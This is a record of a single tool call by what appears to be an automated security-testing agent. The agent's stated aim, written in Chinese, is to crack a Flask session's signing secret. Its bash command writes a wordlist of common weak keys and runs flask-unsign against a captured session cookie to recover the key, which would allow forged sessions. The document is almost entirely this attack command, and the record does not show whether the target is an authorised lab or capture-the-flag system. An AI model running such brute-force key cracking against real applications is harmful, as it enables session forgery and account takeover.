# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用常见密钥字典尝试破解 Flask 会话签名","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cat \u003e /tmp/wl.txt \u003c\u003c'EOF'\nsecret\nsecret_key\nsecretkey\nSECRET_KEY\nchangeme\npassword\nadmin\ndev\ndevelopment\nflask\nflask-secret-key\nsupersecret\nsuper_secret_key\nmysecretkey\nkey\n123456\nqwerty\nletmein\ns3cr3t\nSecretKey\nCHANGE_ME\nhardsecretkey\nsecr3t\nsUp3rS3cr3tK3y\nEOF\nflask-unsign --unsign --cookie 'eyJ1c2VyX2lkIjoxMDAzMn0.aw1xEw._q8Kc7yh1yH6sXjaObUQVzsaErA' --wordlist /tmp/wl.txt --no-literal-eval 2\u003e\u00261 | tail -15","timeout":60},"identifier":"brute_flask_secret_common"}
```

